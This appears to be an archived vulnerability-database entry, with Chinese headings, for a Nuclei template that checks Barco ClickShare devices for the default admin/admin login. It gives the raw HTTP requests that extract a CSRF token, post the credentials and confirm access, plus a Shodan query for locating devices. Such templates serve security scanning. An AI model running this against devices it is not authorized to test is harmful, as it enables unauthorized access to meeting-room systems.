---
title: 'barco-clickshare-default-login: Barco ClickShare - Default Login'
cve: ''
severity: 高危
type: ''
vendor: barco
product: Barco ClickShare
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/barco-clickshare-default-login.yaml
biupoc_url: https://poc.biu.life/ti/aeoTDQpiqcVlmFvKKVEJkhYwZ0LaJjhMVJcIVqgjDBoAiLLRFvvdOK5GJRxkbb1AVEV43CaVm5ogABZ_xHin4svlVB51qz2gTmhG
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/barco-clickshare-default-login.yaml
- https://www.barco.com/en/support/knowledge-base/4292-clickshare-base-unit-wifi-and-web-configurator-password
- https://www.barco.com/en/support/knowledge-base/2324-clickshare-configurator-connections
- https://modemly.com/Barco-ClickShare-router-setup
- https://www.192-168-1-1-ip.co/router/barco/clickshare/12181/
- https://devicebase.net/en/barco-clickshare-cse-200/questions/what-is-the-default-password-for-clickshare-wifi-and-admin-access/or
- https://www.barco.com/en/support/knowledge-base/5273-i-cant-access-the-web-interface-of-my-base-unit
---

# barco-clickshare-default-login: Barco ClickShare - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aeoTDQpiqcVlmFvKKVEJkhYwZ0LaJjhMVJcIVqgjDBoAiLLRFvvdOK5GJRxkbb1AVEV43CaVm5ogABZ_xHin4svlVB51qz2gTmhG) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Barco ClickShare
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Barco ClickShare contains a default login vulnerability. Default login password 'admin' was found.

## PoC

```yaml
id: barco-clickshare-default-login

info:
  name: Barco ClickShare - Default Login
  author: ritikchaddha
  severity: high
  description: |
    Barco ClickShare contains a default login vulnerability. Default login password 'admin' was found.
  classification:
    cpe: cpe:2.3:o:barco:clickshare_cs-100_huddle_firmware:*:*:*:*:*:*:*:*
  metadata:
    max-request: 3
    vendor: barco
    product: clickshare_cs-100_huddle_firmware
    shodan-query: "ClickShareSession"
  tags: default-login,barco,clickshare,vuln

http:
  - raw:
      - |
        GET /login HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /login/log_me_in HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        csrf_protection_token={{token}}&username={{username}}&password={{password}}&eula_accepted=true
      - |
        GET /configuration_wizard HTTP/1.1
        Host: {{Hostname}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin
    matchers:
      - type: dsl
        dsl:
          - 'status_code_2 == 303 || status_code_2 == 302'
          - 'contains(body_3, "ClickShare Configuration Wizard")'
          - 'contains(location_2, "/dashboard")'
        condition: and

    extractors:
      - type: regex
        part: body
        name: token
        group: 1
        regex:
          - '="csrf_protection_token" value="([0-9a-z]+)" \/>'
        internal: true
# digest: 4a0a00473045022100e15d5b5366ea779fe5e4b1e83229b7abe635448cb3a8ade3ddae9a7e7055dd46022047eadc94f41ed7592d60c0d0df79e21a8a5feead9998a8fff744e3a0b19c8b18:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_barco-clickshare-default-login-barco-clickshare-default-login.yaml`](../../pocs/2025/2025_barco-clickshare-default-login-barco-clickshare-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/barco-clickshare-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/barco-clickshare-default-login.yaml
- https://www.barco.com/en/support/knowledge-base/4292-clickshare-base-unit-wifi-and-web-configurator-password
- https://www.barco.com/en/support/knowledge-base/2324-clickshare-configurator-connections
- https://modemly.com/Barco-ClickShare-router-setup
- https://www.192-168-1-1-ip.co/router/barco/clickshare/12181/
- https://devicebase.net/en/barco-clickshare-cse-200/questions/what-is-the-default-password-for-clickshare-wifi-and-admin-access/or
- https://www.barco.com/en/support/knowledge-base/5273-i-cant-access-the-web-interface-of-my-base-unit
